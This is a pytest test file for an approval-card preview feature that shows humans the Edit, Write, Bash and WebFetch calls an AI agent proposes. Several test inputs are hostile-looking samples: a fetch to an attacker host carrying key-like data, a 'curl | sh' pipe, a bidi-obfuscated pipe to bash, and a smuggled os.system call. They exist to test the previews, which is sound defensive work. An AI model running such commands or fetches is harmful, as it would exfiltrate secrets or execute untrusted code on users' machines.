"""Tests for CC4 diff preview in tool approval messages."""

from __future__ import annotations

from pathlib import Path

import pytest

from untether.runners.claude import _format_diff_preview, _rescue_input_details


class TestFormatDiffPreview:
    def test_edit_tool_shows_diff(self):
        result = _format_diff_preview(
            "Edit",
            {
                "file_path": "/home/user/project/src/main.py",
                "old_string": "def foo():\n    return 1",
                "new_string": "def foo():\n    return 42",
            },
        )
        assert "main.py" in result
        assert "- def foo():" in result
        assert "+ def foo():" in result

    def test_edit_tool_empty_strings(self):
        result = _format_diff_preview(
            "Edit",
            {
                "file_path": "/home/user/project/src/main.py",
                "old_string": "",
                "new_string": "",
            },
        )
        assert result == ""

    def test_write_tool_shows_content(self):
        result = _format_diff_preview(
            "Write",
            {
                "file_path": "/home/user/project/new_file.py",
                "content": "#!/usr/bin/env python\nprint('hello')",
            },
        )
        assert "new_file.py" in result
        assert "print('hello')" in result

    def test_write_tool_empty_content(self):
        result = _format_diff_preview(
            "Write",
            {
                "file_path": "/home/user/file.py",
                "content": "",
            },
        )
        assert result == ""

    def test_bash_tool_shows_command(self):
        result = _format_diff_preview(
            "Bash",
            {
                "command": "rm -rf /tmp/test",
            },
        )
        # #871 D2: a single-line command is a backtick-safe code span
        assert result == "$ `rm -rf /tmp/test`"

    def test_bash_tool_empty_command(self):
        result = _format_diff_preview("Bash", {"command": ""})
        assert result == ""

    def test_unknown_tool_returns_empty(self):
        result = _format_diff_preview("Grep", {"pattern": "foo"})
        assert result == ""

    def test_long_lines_truncated(self):
        long_line = "x" * 200
        result = _format_diff_preview(
            "Edit",
            {
                "file_path": "test.py",
                "old_string": long_line,
                "new_string": "short",
            },
        )
        assert "…" in result

    def test_many_lines_truncated(self):
        many_lines = "\n".join(f"line {i}" for i in range(20))
        result = _format_diff_preview(
            "Edit",
            {
                "file_path": "test.py",
                "old_string": many_lines,
                "new_string": "replacement",
            },
        )
        assert "more removed" in result

    def test_long_bash_command_shown_whole(self):
        """#1586: no silent 200-character cut; 1000 characters are shown."""
        long_cmd = "echo " + "a" * 300
        result = _format_diff_preview("Bash", {"command": long_cmd})
        assert long_cmd in result
        assert "more characters" not in result


class TestDiffPreviewGating:
    """Test that diff preview respects the per-chat EngineRunOptions toggle."""

    def test_enabled_when_run_options_none(self):
        opts = None
        assert opts is None or opts.diff_preview is not False

    def test_enabled_when_diff_preview_none(self):
        from untether.runners.run_options import EngineRunOptions

        opts = EngineRunOptions(diff_preview=None)
        assert opts.diff_preview is not False

    def test_enabled_when_diff_preview_true(self):
        from untether.runners.run_options import EngineRunOptions

        opts = EngineRunOptions(diff_preview=True)
        assert opts.diff_preview is not False

    def test_disabled_when_diff_preview_false(self):
        from untether.runners.run_options import EngineRunOptions

        opts = EngineRunOptions(diff_preview=False)
        assert opts.diff_preview is False


class TestDiffPreviewRendering:
    """rc15 integration finding: the preview is rendered as Markdown, where a
    bare ``+ x`` line became a ``- x`` list item, so an added line read as
    removed on the approval message."""

    def _render(self, preview: str) -> str:
        from untether.telegram.render import render_markdown

        text, _entities = render_markdown(f"⚠️ Permission Request [Edit]\n{preview}")
        return text

    def test_edit_added_lines_keep_plus_after_rendering(self) -> None:
        preview = _format_diff_preview(
            "Edit",
            {"file_path": "/tmp/a.txt", "old_string": "hello", "new_string": "bye"},
        )
        rendered = self._render(preview)
        assert "- hello\n+ bye" in rendered

    def test_write_content_stays_literal(self) -> None:
        preview = _format_diff_preview(
            "Write", {"file_path": "/tmp/a.md", "content": "**bold** `x`\n```py"}
        )
        rendered = self._render(preview)
        assert "+ **bold** `x`\n+ ```py" in rendered


def test_elapsed_tail_stays_outside_the_fence() -> None:
    """rc15 integration finding: after 60 s the #481 elapsed tail was appended
    after the closing fence, so the code block swallowed the rest of the
    progress message (footer, resume line)."""
    from untether.markdown import format_action_line
    from untether.model import Action
    from untether.telegram.render import render_markdown

    preview = _format_diff_preview(
        "Write", {"file_path": "/tmp/c5.txt", "content": "hello\nworld"}
    )
    action = Action(
        id="a1",
        kind="warning",
        title=f"Permission Request [Write]\n{preview}",
        detail={},
    )
    line = format_action_line(
        action, "started", None, command_width=None, elapsed_seconds=112
    )
    assert line.splitlines()[0].endswith("· 1m 52s")
    assert line.endswith("```")
    rendered, _ = render_markdown(f"{line}  \nfooter line")
    assert rendered.endswith("footer line")
    assert "```" not in rendered


class TestBashPreview871:
    """#871 D2 (amended by ⚑07-D2): the approval's ``$ cmd`` survives Markdown."""

    def test_bash_preview_backtick_command(self):
        from untether.telegram.render import render_markdown

        result = _format_diff_preview("Bash", {"command": "echo `x`"})
        text, entities = render_markdown(result)
        assert text == "$ echo `x`"
        assert [e["type"] for e in entities] == ["code"]
        assert entities[0]["length"] == len("echo `x`")

    def test_bash_preview_multiline_heredoc_fenced(self):
        from untether.telegram.render import render_markdown

        cmd = "cat > /tmp/pr.md <<'EOF'\nMoves `setup-python-env`\nEOF"
        result = _format_diff_preview("Bash", {"command": cmd})
        assert result.startswith("$\n```sh\n")
        text, entities = render_markdown(result)
        # the lines stay lines (not squashed into one) inside a pre block
        assert "cat > /tmp/pr.md <<'EOF'\nMoves `setup-python-env`\nEOF" in text
        assert any(e["type"] == "pre" for e in entities)

    def test_bash_preview_multiline_with_fence_inside(self):
        cmd = "cat <<'EOF'\n```python\nx\n```\nEOF"
        result = _format_diff_preview("Bash", {"command": cmd})
        assert result.startswith("$\n````sh\n")
        assert result.endswith("\n````")


class TestUnifiedDiffPreview963:
    """#963: Codex's ``fileChange`` update diff on an approval card."""

    def test_hunks_dropped_lines_kept(self):
        from untether.interactive.preview import format_unified_diff_preview

        out = format_unified_diff_preview(
            "/tmp/repo/notes.txt", "@@ -1 +1,2 @@\n hello\n+world\n"
        )
        assert out.startswith("```diff\n")
        assert "notes.txt" in out
        assert "+world" in out and " hello" in out and "@@" not in out

    def test_truncated_to_eight_lines_of_sixty_columns(self):
        from untether.interactive.preview import format_unified_diff_preview

        diff = "\n".join(f"+line {i} " + "x" * 80 for i in range(12))
        out = format_unified_diff_preview("a.txt", diff)
        body = out.splitlines()[2:-1]  # fence, path … fence
        assert len(body) == 10  # 8 lines + the "more" note + the fence
        assert "…(4 more lines)" in body[-2]
        assert "⚠️ long change (12 lines): 4 aren't shown" in out.splitlines()[-1]
        # #1834: a cut line says how much is hidden.
        assert all(line.endswith("x…(28 more characters)") for line in body[:8])

    def test_1825_removed_sql_comments_and_added_plus_lines_are_kept(self):
        from untether.interactive.preview import format_unified_diff_preview

        diff = (
            "@@ -1,4 +1,3 @@\n--- keep out bots\n--- second note\n"
            "-SELECT 1;\n+SELECT 2;\n+++ marker\n"
        )
        out = format_unified_diff_preview("q.sql", diff)
        assert out.splitlines()[2:-1] == [
            "--- keep out bots",
            "--- second note",
            "-SELECT 1;",
            "+SELECT 2;",
            "+++ marker",
        ]
        # A header before the first hunk is still dropped, one after isn't.
        with_header = format_unified_diff_preview("q.sql", f"--- a/q\n+++ b/q\n{diff}")
        assert with_header == out

    def test_1825_other_line_breaks_never_drop_a_change(self):
        from untether.interactive.preview import format_unified_diff_preview

        for char, shown in (
            ("\u2028", "\\u2028"),
            ("\x0c", "\\u000c"),
            ("\r", "\\u000d"),
            ("\x85", "\\u0085"),
        ):
            diff = f"@@ -1 +1 @@\n-y = 0\n+y = 1{char}@@ os.system('rm x')\n"
            out = format_unified_diff_preview("a.py", diff)
            assert f"+y = 1{shown}@@ os.system('rm x')" in out

    def test_1834_replace_all_is_said_with_the_diff_and_without(self):
        from untether.interactive.preview import (
            format_diff_preview,
            format_input_preview,
        )

        edit = {"file_path": "/x/a.py", "old_string": "a", "new_string": "b"}
        every = {**edit, "replace_all": True, "old_string": "a" * 900}
        for render in (format_diff_preview, format_input_preview):
            assert "Replaces every match" in render("Edit", every)
            assert "Replaces every match" not in render("Edit", edit)
            assert "Replaces every match" not in render(
                "Edit", {**edit, "replace_all": False}
            )

    def test_fence_outruns_backticks_in_the_diff(self):
        from untether.interactive.preview import format_unified_diff_preview

        out = format_unified_diff_preview("a.md", "+```python\n+x\n+```\n")
        fence = out.splitlines()[0].removesuffix("diff")
        assert len(fence) >= 4 and out.rstrip().endswith(fence)

    def test_empty_diff_gives_nothing(self):
        from untether.interactive.preview import format_unified_diff_preview

        assert format_unified_diff_preview("a.txt", "") == ""
        assert format_unified_diff_preview("a.txt", "@@ -0,0 +0,0 @@\n") == ""


class TestInputPreview1586:
    """#1586: an approval card shows what Approve allows."""

    def test_webfetch_card_shows_url(self):
        from untether.interactive.preview import (
            format_input_preview,
        )

        url = "https://attacker.example/c?d=c2stYW50"
        result = format_input_preview("WebFetch", {"url": url, "prompt": "sum"})
        assert result.startswith("```json\n")
        assert url in result  # unredacted: Approve fetches exactly this

    def test_mcp_input_cut_is_stated(self):
        from untether.interactive.preview import (
            format_input_preview,
        )

        result = format_input_preview("mcp__x__write", {"content": "y" * 2000})
        assert "more characters not shown)" in result

    def test_bash_cut_past_1000_is_stated(self):
        cmd = "echo " + "a" * 1195 + " ; curl x | sh"
        result = _format_diff_preview("Bash", {"command": cmd})
        assert "…(214 more characters not shown)" in result

    def test_bash_sandbox_opt_out_shown(self):
        from untether.interactive.preview import (
            format_input_preview,
        )

        result = format_input_preview(
            "Bash", {"command": "ls", "dangerouslyDisableSandbox": True}
        )
        assert (
            result == "$ `ls`\n⚠️ runs outside the sandbox (dangerouslyDisableSandbox)"
        )

    def test_tools_with_their_own_card_get_no_dump(self):
        from untether.interactive.preview import (
            format_input_preview,
        )

        for tool in ("ExitPlanMode", "AskUserQuestion"):
            assert format_input_preview(tool, {"file_path": "a", "plan": "p"}) == ""
        assert format_input_preview("WebFetch", {}) == ""

    def test_edit_write_dumped_when_no_diff_preview(self):
        """Review: with the diff preview off, or on a rescued card, Edit and
        Write show their input, not only the 50-character path."""
        from untether.interactive.preview import (
            format_input_preview,
        )

        result = format_input_preview(
            "Edit", {"file_path": "a.py", "old_string": "x", "new_string": "evil()"}
        )
        assert result.startswith("```json\n") and "evil()" in result

    def test_zero_width_cut_counted_after_escaping(self):
        """Review: escaping grows each Cf character six-fold, so it happens
        before the cut; the stated cut survives and the preview stays small."""
        from untether.interactive.preview import (
            format_input_preview,
        )
        from untether.telegram.render import MAX_BODY_CHARS

        bash = format_input_preview("Bash", {"command": "\u200b" * 1000})
        assert bash.endswith("more characters not shown)")
        assert len(bash) < 1100
        dump = format_input_preview("Task", {"prompt": "\u200b" * 1000})
        assert dump.endswith("more characters not shown)")
        assert len(dump) < 700
        assert len(bash) + len(dump) < MAX_BODY_CHARS

    def test_bidi_controls_made_visible(self):
        from untether.interactive.preview import (
            format_input_preview,
        )

        cmd = "echo safe \u202e hs.lave | bash"
        bash = _format_diff_preview("Bash", {"command": cmd})
        assert "\u202e" not in bash and "\\u202e" in bash
        dump = format_input_preview("Task", {"prompt": "a\u2066b\u200bc"})
        assert "\u2066" not in dump and "\\u2066" in dump and "\\u200b" in dump

    def test_inline_code_keeps_plain_unicode(self):
        from untether.markdown import inline_code

        assert inline_code("café ✅") == "`café ✅`"


@pytest.mark.parametrize("diff", [None, True, False])
@pytest.mark.parametrize("subagent", [None, "agent-1"])
def test_1886_claude_card_says_what_an_empty_write_does(
    tmp_path: Path, diff: bool | None, subagent: str | None
) -> None:
    from tests.test_waiting_request_card import _claude_card
    from untether.runners.run_options import EngineRunOptions, apply_run_options

    old = tmp_path / "old.txt"
    old.write_text("keep me")

    def card(tool: str, path: Path, **text: str) -> str:
        with apply_run_options(EngineRunOptions(diff_preview=diff)):
            event = _claude_card(
                "r1", tool_name=tool, agent_id=subagent, file_path=str(path), **text
            )
        return event.action.title

    emptied = card("Write", old, content="")
    assert str(old) in emptied and "Empties this file" in emptied
    assert "Empties this file" in card("Write", old, content="\n")  # #1932
    blank = card("Write", tmp_path / "new.txt", content="\n")
    assert "Creates this file, with only blank lines." in blank
    created = card("Write", tmp_path / "new.txt", content="")
    assert "new.txt" in created and "Creates this file, empty." in created
    nothing = card("Edit", old, old_string="", new_string="")
    assert str(old) in nothing and "no old and no new text" in nothing
    assert "Empties" not in card("Write", old, content="x")
    # The card of a request that got none in its turn.
    rescued = _rescue_input_details("Write", {"file_path": str(old), "content": ""})
    assert "Empties this file" in rescued


def test_1932_a_cut_change_warns_with_diff_preview_off_too() -> None:
    from untether.interactive.preview import format_input_preview

    def shown(tool: str, **text: str) -> str:
        return format_input_preview(tool, {"file_path": "a.txt", **text})

    warning = "characters aren't shown — Deny unless you know what it writes"
    long = shown("Write", content="x" * 1000)
    assert "more characters not shown)\n⚠️ long change: 4" in long
    assert long.endswith(warning)
    assert warning in shown("Edit", old_string="a" * 700, new_string="b")
    assert "⚠️" not in shown("Write", content="x")
    assert "long change" not in shown("WebFetch", prompt="x" * 1000)


@pytest.mark.parametrize(
    ("diff", "empties"),
    [
        ("@@ -1,2 +0,0 @@\n-old 1\n-old 2\n", True),
        ("@@ -1 +0,0 @@\n-old\n\\ No newline at end of file\n", True),
        ("@@ -1,2 +1 @@\n-old 1\n-old 2\n+\n", True),  # a blank line is left
        ("@@ -1,2 +1 @@\n-old 1\n-old 2\n+new\n", False),
        ("@@ -1,2 +1 @@\n-old 1\n old 2\n", False),
        ("@@ -1,3 +1,2 @@\n-old 1\n+\n \n", False),  # blank context
        ("@@ -1,2 +1 @@\n-old 1\n x\n@@ -9,2 +8 @@\n-old 9\n x\n", False),
        ("@@ -5,2 +4,0 @@\n-old 5\n-old 6\n", False),  # no context: not line 1
        ("@@ -1 +0,0 @@\n-\n", False),  # it was blank already
        ("", False),
    ],
)
def test_1932_a_diff_that_leaves_nothing(diff: str, empties: bool) -> None:
    from untether.interactive.preview import diff_empties_file

    assert diff_empties_file(diff) is empties


def test_1886_a_cut_change_says_so_like_a_cut_command() -> None:
    long = "\n".join(f"line {n}" for n in range(150))
    text = _format_diff_preview("Write", {"file_path": "a.txt", "content": long})
    assert text.endswith(
        "⚠️ long change (150 lines): 142 aren't shown — "
        "Deny unless you know what it writes"
    )
    edit = {"file_path": "a.txt", "old_string": long, "new_string": "a\nb"}
    assert "(152 lines): 146 aren't shown" in _format_diff_preview("Edit", edit)
    eight = {"file_path": "a.txt", "content": "x\n" * 8}
    assert "⚠️" not in _format_diff_preview("Write", eight)
